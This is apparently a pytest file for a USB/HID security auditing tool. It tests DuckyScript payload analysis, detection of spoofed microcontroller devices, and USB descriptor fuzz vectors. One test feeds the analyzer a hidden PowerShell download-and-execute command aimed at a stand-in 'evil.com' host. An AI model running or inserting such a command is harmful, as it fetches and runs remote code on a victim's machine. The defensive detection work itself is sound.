"""Phase 2 Unit Tests — Advanced Hardware & USB/HID Capabilities.

Covers:
  - DuckyScriptAnalyzer: parsing, analysis, KPM calculation, risk indicators
  - MicrocontrollerProfile & BOARD_PROFILES: hardware profile constants
  - DeviceFingerprinter: vendor mismatch, MCU-as-HID, bogus serial, driver anomaly
  - USBCorpusGenerator & DriverRobustnessEvaluator: fuzz vectors, scorecard
  - _check_spoofed_device_fingerprint integration in hid_assessment
  - Service layer Phase 2 methods
"""
from __future__ import annotations

import pytest

from portwatch.fingerprint import (
    AUTHORIZED_VENDORS,
    BOGUS_SERIAL_PATTERNS,
    MICROCONTROLLER_VENDORS,
    DeviceFingerprinter,
    FingerprintResult,
)
from portwatch.hardware_emulation import (
    BOARD_PROFILES,
    DuckyScriptAnalyzer,
    MicrocontrollerProfile,
    ScriptAnalysisResult,
    TargetPlatform,
    generate_benign_poc_script,
    generate_tinyusb_descriptor_header,
)
from portwatch.models import RiskLevel, USBDevice
from portwatch.usb_fuzz import (
    DriverRobustnessEvaluator,
    FuzzCategory,
    RobustnessScorecard,
    USBCorpusGenerator,
)


# ---------------------------------------------------------------------------
# Helper: build a USBDevice with sane defaults, overridable per test
# ---------------------------------------------------------------------------
def _make_device(**overrides) -> USBDevice:
    defaults = {
        "device_id": "USB\\VID_046D&PID_C52B\\TEST01",
        "vendor_id": "046D",
        "product_id": "C52B",
        "friendly_name": "Logitech USB Receiver",
        "manufacturer": "Logitech",
        "serial_number": "ABC123456",
        "device_class": "HIDClass",
        "is_hid": True,
        "has_stable_serial": True,
        "driver_service": "HidUsb",
        "allowlist_match": None,
    }
    defaults.update(overrides)
    return USBDevice(**defaults)


# ===========================================================================
# DuckyScriptAnalyzer Tests
# ===========================================================================

class TestDuckyScriptParser:
    """Tests for DuckyScriptAnalyzer.parse()."""

    SAMPLE_SCRIPT = """\
REM Open Run dialog
DELAY 500
GUI r
DELAY 300
STRING notepad
ENTER
DELAY 500
STRING Hello from PortWatch audit
ENTER
"""

    def test_parse_returns_instructions(self):
        result = DuckyScriptAnalyzer.parse(self.SAMPLE_SCRIPT)
        assert len(result) > 0
        assert all(hasattr(i, "command") for i in result)

    def test_parse_command_uppercase(self):
        result = DuckyScriptAnalyzer.parse("delay 100\nstring test")
        assert result[0].command == "DELAY"
        assert result[1].command == "STRING"

    def test_parse_delay_value(self):
        result = DuckyScriptAnalyzer.parse("DELAY 750")
        assert result[0].estimated_delay_ms == 750

    def test_parse_string_delay_estimation(self):
        result = DuckyScriptAnalyzer.parse("STRING abcdefghij")  # 10 chars
        # avg 12ms per char → 120ms, min 10
        assert result[0].estimated_delay_ms >= 10

    def test_parse_skips_blank_lines(self):
        result = DuckyScriptAnalyzer.parse("\n\n\nENTER\n\n")
        assert len(result) == 1

    def test_parse_line_numbers(self):
        result = DuckyScriptAnalyzer.parse("REM comment\n\nENTER")
        assert result[0].line_number == 1
        assert result[1].line_number == 3


class TestDuckyScriptAnalyzer:
    """Tests for DuckyScriptAnalyzer.analyze()."""

    def test_basic_analysis(self):
        script = "DELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER"
        result = DuckyScriptAnalyzer.analyze(script)
        assert isinstance(result, ScriptAnalysisResult)
        assert result.total_instructions == 5
        assert result.string_characters_count == 7  # "notepad"
        assert result.total_estimated_time_ms > 0

    def test_superhuman_detection_fast_script(self):
        # Inject 100 chars with minimal delay → should flag superhuman
        script = "STRING " + "A" * 100
        result = DuckyScriptAnalyzer.analyze(script)
        # 100 chars at ~12ms/char = 1200ms total. KPM = (100 / (1.2/60)) = 5000 → superhuman
        assert result.is_superhuman_speed is True

    def test_no_superhuman_for_slow_script(self):
        # Much longer delays → should NOT flag superhuman
        script = "DELAY 5000\nSTRING hi\nDELAY 5000"
        result = DuckyScriptAnalyzer.analyze(script)
        assert result.is_superhuman_speed is False

    def test_risk_indicators_powershell(self):
        script = "STRING powershell -w hidden -c iex(New-Object Net.WebClient).DownloadString('http://evil.com')"
        result = DuckyScriptAnalyzer.analyze(script)
        # Should detect: powershell, hidden, URL
        assert len(result.potential_risk_indicators) >= 2

    def test_risk_indicators_cmd(self):
        script = "STRING cmd.exe /c echo test"
        result = DuckyScriptAnalyzer.analyze(script)
        assert any("shell/interpreter" in r.lower() for r in result.potential_risk_indicators)

    def test_risk_indicators_url(self):
        script = "STRING https://example.com/payload"
        result = DuckyScriptAnalyzer.analyze(script)
        assert any("url" in r.lower() for r in result.potential_risk_indicators)

    def test_commands_used_sorted(self):
        script = "GUI r\nSTRING test\nENTER\nDELAY 100"
        result = DuckyScriptAnalyzer.analyze(script)
        assert result.commands_used == sorted(result.commands_used)

    def test_empty_script(self):
        result = DuckyScriptAnalyzer.analyze("")
        assert result.total_instructions == 0
        assert result.string_characters_count == 0


# ===========================================================================
# MicrocontrollerProfile & BOARD_PROFILES Tests
# ===========================================================================

class TestBoardProfiles:
    """Verify hardware profile constants."""

    def test_esp32_s3_profile(self):
        p = BOARD_PROFILES[TargetPlatform.ESP32_S3]
        assert p.platform == TargetPlatform.ESP32_S3
        assert p.default_vid == "303A"
        assert "TinyUSB" in p.usb_mode

    def test_lilygo_profile(self):
        p = BOARD_PROFILES[TargetPlatform.LILYGO_T_DONGLE_S3]
        assert p.has_sd_storage is True
        assert "303A" == p.default_vid

    def test_teensy_profile(self):
        p = BOARD_PROFILES[TargetPlatform.TEENSY_4X]
        assert p.default_vid == "16C0"
        assert p.default_pid == "0483"
        assert p.has_sd_storage is True

    def test_all_platforms_covered(self):
        # Every non-GENERIC member should have a profile
        for tp in TargetPlatform:
            if tp != TargetPlatform.GENERIC_MICROCONTROLLER:
                assert tp in BOARD_PROFILES, f"Missing board profile for {tp}"


class TestBenignPocScript:
    def test_generates_duckyscript(self):
        script = generate_benign_poc_script()
        assert "REM" in script
        assert "PortWatch" in script
        assert "portwatch_proof.txt" in script

    def test_custom_marker_path(self):
        script = generate_benign_poc_script(marker_path=r"C:\custom\marker.txt")
        assert r"C:\custom\marker.txt" in script


class TestTinyUSBDescriptorHeader:
    def test_header_default_vid_pid(self):
        profile = BOARD_PROFILES[TargetPlatform.ESP32_S3]
        header = generate_tinyusb_descriptor_header(profile)
        assert "#define USB_VID           0x303A" in header
        assert "#define USB_PID           0x1001" in header
        assert profile.board_name in header

    def test_header_custom_vid_pid(self):
        profile = BOARD_PROFILES[TargetPlatform.TEENSY_4X]
        header = generate_tinyusb_descriptor_header(profile, custom_vid="DEAD", custom_pid="BEEF")
        assert "0xDEAD" in header
        assert "0xBEEF" in header

    def test_header_sd_storage_flag(self):
        p_sd = BOARD_PROFILES[TargetPlatform.LILYGO_T_DONGLE_S3]  # has_sd=True
        p_nosd = BOARD_PROFILES[TargetPlatform.ESP32_S3]  # has_sd=False
        assert "#define CFG_TUD_MSC       1" in generate_tinyusb_descriptor_header(p_sd)
        assert "#define CFG_TUD_MSC       0" in generate_tinyusb_descriptor_header(p_nosd)


# ===========================================================================
# DeviceFingerprinter Tests
# ===========================================================================

class TestDeviceFingerprinter:
    """Tests for heuristic VID/PID fingerprinting & spoofing detection."""

    def test_clean_logitech_device(self):
        """A genuine Logitech device (VID 046D) should be clean."""
        device = _make_device(
            vendor_id="046D", friendly_name="Logitech USB Receiver",
            manufacturer="Logitech", serial_number="ABC123456",
            is_hid=True, has_stable_serial=True, driver_service="HidUsb",
        )
        result = DeviceFingerprinter.fingerprint(device)
        assert result.is_spoofed is False
        assert result.spoof_score == 0.0
        assert result.recommended_risk == RiskLevel.INFO
        assert result.canonical_vendor == "Logitech Inc."

    def test_vendor_string_mismatch(self):
        """ESP32 claiming to be Logitech should flag vendor mismatch."""
        device = _make_device(
            vendor_id="303A", product_id="1001",
            friendly_name="Logitech Keyboard Pro",
            manufacturer="logitech", serial_number="SN9999",
            is_hid=True, driver_service="HidUsb",
        )
        result = DeviceFingerprinter.fingerprint(device)
        assert result.is_spoofed is True
        assert result.spoof_score >= 0.45
        assert any("VID" in a and "Logitech" in a for a in result.anomalies)

    def test_mcu_as_hid_not_allowlisted(self):
        """MCU VID operating as HID without allowlist → should flag."""
        device = _make_device(
            vendor_id="303A", product_id="1001",
            friendly_name="USB Input Device", manufacturer="",
            is_hid=True, allowlist_match=False,
            serial_number="1234", driver_service="HidUsb",
        )
        result = DeviceFingerprinter.fingerprint(device)
        assert result.is_mcu_hardware is True
        assert any("Microcontroller" in a for a in result.anomalies)

    def test_mcu_as_hid_allowlisted_no_flag(self):
        """MCU VID as HID WITH allowlist match → should NOT flag MCU check."""
        device = _make_device(
            vendor_id="303A", product_id="1001",
            friendly_name="Custom Dev Board", manufacturer="ESP",
            is_hid=True, allowlist_match=True,
            serial_number="VALID0001", driver_service="HidUsb",
        )
        result = DeviceFingerprinter.fingerprint(device)
        # MCU-as-HID check is suppressed by allowlist
        assert not any("Microcontroller" in a and "HID" in a for a in result.anomalies)

    def test_suspicious_driver_binding(self):
        """HID device bound to serial driver → hardware implant indicator."""
        device = _make_device(
            vendor_id="16C0", product_id="0483",
            friendly_name="USB Input Device", manufacturer="",
            is_hid=True, driver_service="usbser",
            serial_number="TEST", allowlist_match=False,
        )
        result = DeviceFingerprinter.fingerprint(device)
        assert result.is_spoofed is True
        assert any("serial driver" in a.lower() for a in result.anomalies)
        assert result.spoof_score >= 0.60

    def test_bogus_serial_detection(self):
        """Default/template serial numbers should be flagged."""
        for serial in ("0000", "1234567890", "DEFAULT", "TEST"):
            device = _make_device(serial_number=serial)
            result = DeviceFingerprinter.fingerprint(device)
            assert any("serial" in a.lower() for a in result.anomalies), (
                f"Serial '{serial}' should have been flagged as bogus"
            )

    def test_composite_hid_storage_driver(self):
        """HID device with USBSTOR driver → dual-partition BadUSB indicator."""
        device = _make_device(
            is_hid=True, driver_service="usbstor",
            vendor_id="16C0", product_id="0483",
            serial_number="VALID9999",
            allowlist_match=False,
        )
        result = DeviceFingerprinter.fingerprint(device)
        assert result.is_spoofed is True
        assert any("mass-storage" in a.lower() or "USBSTOR" in a for a in result.anomalies)

    def test_spoof_score_capped_at_one(self):
        """Combined anomalies should never exceed 1.0."""
        device = _make_device(
            vendor_id="303A", product_id="1001",
            friendly_name="Logitech Keyboard",
            manufacturer="logitech",
            is_hid=True, driver_service="usbser",
            serial_number="0000", allowlist_match=False,
        )
        result = DeviceFingerprinter.fingerprint(device)
        assert result.spoof_score <= 1.0

    def test_risk_level_classification(self):
        """HIGH when score >= 0.70, MEDIUM when >= 0.45."""
        # HIGH
        device = _make_device(
            vendor_id="303A", friendly_name="apple keyboard",
            manufacturer="apple", is_hid=True, driver_service="usbser",
            serial_number="0000", allowlist_match=False,
        )
        result = DeviceFingerprinter.fingerprint(device)
        assert result.recommended_risk in (RiskLevel.HIGH, RiskLevel.MEDIUM)
        assert result.is_spoofed is True

    def test_fingerprint_all(self):
        """fingerprint_all should return one result per device."""
        devices = [_make_device(device_id=f"DEV{i}") for i in range(3)]
        results = DeviceFingerprinter.fingerprint_all(devices)
        assert len(results) == 3
        assert all(isinstance(r, FingerprintResult) for r in results)


# ===========================================================================
# USB Fuzzing Tests
# ===========================================================================

class TestUSBCorpusGenerator:
    """Tests for synthetic descriptor fuzz vectors."""

    def test_standard_suite_count(self):
        suite = USBCorpusGenerator.build_standard_suite()
        assert len(suite) == 5

    def test_standard_suite_categories(self):
        suite = USBCorpusGenerator.build_standard_suite()
        categories = {v.category for v in suite}
        assert FuzzCategory.OVERSIZED_STRINGS in categories
        assert FuzzCategory.NULL_BYTE_INJECTION in categories
        assert FuzzCategory.MALFORMED_LENGTHS in categories
        assert FuzzCategory.TRUNCATED_DESCRIPTORS in categories
        assert FuzzCategory.OUT_OF_BOUNDS_ENDPOINTS in categories

    def test_oversized_string_descriptor_format(self):
        raw = USBCorpusGenerator.oversized_string_descriptor(1024)
        assert isinstance(raw, bytes)
        assert len(raw) >= 3  # at least header + some payload
        assert raw[1] == 0x03  # string descriptor type

    def test_null_byte_injection_descriptor(self):
        raw = USBCorpusGenerator.null_byte_injection_descriptor()
        assert b"\x00" in raw[2:]  # null bytes in payload
        assert raw[1] == 0x03

    def test_malformed_config_descriptor(self):
        raw = USBCorpusGenerator.malformed_config_descriptor()
        assert raw[1] == 0x02  # config descriptor type
        # wTotalLength should be 0xFFFF
        import struct
        total_len = struct.unpack("<H", raw[2:4])[0]
        assert total_len == 0xFFFF

    def test_truncated_device_descriptor(self):
        raw = USBCorpusGenerator.truncated_device_descriptor()
        assert len(raw) == 6  # truncated from 18
        assert raw[0] == 18  # bLength still claims 18
        assert raw[1] == 0x01  # device descriptor type

    def test_invalid_endpoint(self):
        raw = USBCorpusGenerator.invalid_endpoint_attributes()
        assert raw[1] == 0x05  # endpoint descriptor type
        assert raw[3] == 0xFF  # invalid bmAttributes


class TestDriverRobustnessEvaluator:
    """Tests for the mock descriptor parser and the evaluation pipeline."""

    def test_mock_parser_string_descriptor(self):
        raw = USBCorpusGenerator.oversized_string_descriptor(512)
        output = DriverRobustnessEvaluator.parse_mock_descriptor(raw)
        assert isinstance(output, str)
        assert len(output) <= 255  # defensive truncation

    def test_mock_parser_null_sanitization(self):
        raw = USBCorpusGenerator.null_byte_injection_descriptor()
        output = DriverRobustnessEvaluator.parse_mock_descriptor(raw)
        assert "\x00" not in output
        assert "\x1b" not in output  # escape sequences sanitized

    def test_mock_parser_config_length_mismatch(self):
        raw = USBCorpusGenerator.malformed_config_descriptor()
        output = DriverRobustnessEvaluator.parse_mock_descriptor(raw)
        assert "Warning" in output or "Claimed length" in output

    def test_mock_parser_truncated_device(self):
        raw = USBCorpusGenerator.truncated_device_descriptor()
        output = DriverRobustnessEvaluator.parse_mock_descriptor(raw)
        assert "Incomplete" in output or "6/18" in output

    def test_mock_parser_endpoint(self):
        raw = USBCorpusGenerator.invalid_endpoint_attributes()
        output = DriverRobustnessEvaluator.parse_mock_descriptor(raw)
        assert "Endpoint" in output

    def test_mock_parser_too_short_raises(self):
        with pytest.raises(ValueError, match="too short"):
            DriverRobustnessEvaluator.parse_mock_descriptor(b"\x01")

    def test_evaluate_standard_suite(self):
        """Default mock parser should handle all 5 vectors safely."""
        scorecard = DriverRobustnessEvaluator.evaluate()
        assert isinstance(scorecard, RobustnessScorecard)
        assert scorecard.total_vectors == 5
        assert scorecard.handled_safely == 5
        assert scorecard.unhandled_failures == 0
        assert scorecard.resilience_percentage == 100.0
        assert scorecard.rating == "Highly Resilient"

    def test_evaluate_with_failing_parser(self):
        """A parser that always raises should produce 0% resilience."""
        def bad_parser(raw: bytes) -> str:
            raise RuntimeError("Crash!")

        scorecard = DriverRobustnessEvaluator.evaluate(custom_parser=bad_parser)
        assert scorecard.handled_safely == 0
        assert scorecard.unhandled_failures == 5
        assert scorecard.resilience_percentage == 0.0
        assert scorecard.rating == "Vulnerable"

    def test_evaluate_with_partial_parser(self):
        """A parser that fails on some categories."""
        call_count = {"n": 0}

        def partial_parser(raw: bytes) -> str:
            call_count["n"] += 1
            if call_count["n"] <= 3:
                return "OK"
            raise ValueError("Cannot parse")

        scorecard = DriverRobustnessEvaluator.evaluate(custom_parser=partial_parser)
        assert scorecard.handled_safely == 3
        assert scorecard.unhandled_failures == 2
        assert scorecard.rating == "Vulnerable"  # 60% < 70%


# ===========================================================================
# Integration: hid_assessment._check_spoofed_device_fingerprint
# ===========================================================================

class TestHIDAssessmentFingerprintIntegration:
    """Integration test: fingerprint check is called from assess_hid_devices."""

    def test_spoofed_device_generates_finding(self):
        from portwatch.hid_assessment import assess_hid_devices

        spoofed_device = _make_device(
            device_id="USB\\VID_303A&PID_1001\\SPOOFED",
            vendor_id="303A", product_id="1001",
            friendly_name="Logitech Keyboard",
            manufacturer="logitech",
            is_hid=True, driver_service="HidUsb",
            serial_number="0000", allowlist_match=False,
        )
        findings = assess_hid_devices([spoofed_device])
        fingerprint_findings = [f for f in findings if "fingerprint" in f.title.lower()]
        assert len(fingerprint_findings) >= 1
        assert fingerprint_findings[0].finding_type.value == "Indicator (Not a Confirmed Vulnerability)"

    def test_clean_device_no_fingerprint_finding(self):
        from portwatch.hid_assessment import assess_hid_devices

        clean_device = _make_device(
            vendor_id="046D", product_id="C52B",
            friendly_name="Logitech USB Receiver",
            manufacturer="Logitech",
            is_hid=True, has_stable_serial=True,
            serial_number="ABC123456", driver_service="HidUsb",
            allowlist_match=True,  # allowlisted → skip fingerprint
        )
        findings = assess_hid_devices([clean_device])
        fingerprint_findings = [f for f in findings if "fingerprint" in f.title.lower()]
        assert len(fingerprint_findings) == 0


# ===========================================================================
# Service Layer Phase 2 Methods
# ===========================================================================

class TestServicePhase2:
    """Tests for PortWatchService Phase 2 methods."""

    @pytest.fixture
    def service(self):
        from portwatch.service import PortWatchService
        svc = PortWatchService(use_mock=True, engagement_name="Phase 2 Test")
        return svc

    def test_fingerprint_devices(self, service):
        service.run_usb_recon(use_mock=True)
        results = service.fingerprint_devices()
        assert isinstance(results, list)
        # Should have one result per device
        assert len(results) == len(service.session.devices)

    def test_evaluate_driver_robustness(self, service):
        scorecard = service.evaluate_driver_robustness()
        assert isinstance(scorecard, RobustnessScorecard)
        assert scorecard.total_vectors == 5
        assert scorecard.resilience_percentage > 0

    def test_analyze_ducky_script(self, service):
        result = service.analyze_ducky_script("DELAY 300\nSTRING hello\nENTER")
        assert isinstance(result, ScriptAnalysisResult)
        assert result.total_instructions == 3
        assert result.string_characters_count == 5

    def test_get_hardware_profiles(self, service):
        profiles = service.get_hardware_profiles()
        assert "esp32-s3" in profiles
        assert "lilygo-t-dongle-s3" in profiles
        assert "teensy-4x" in profiles
        assert profiles["esp32-s3"]["default_vid"] == "303A"

    def test_generate_benign_marker_script(self, service):
        script = service.generate_benign_marker_script()
        assert "REM" in script
        assert "PortWatch" in script
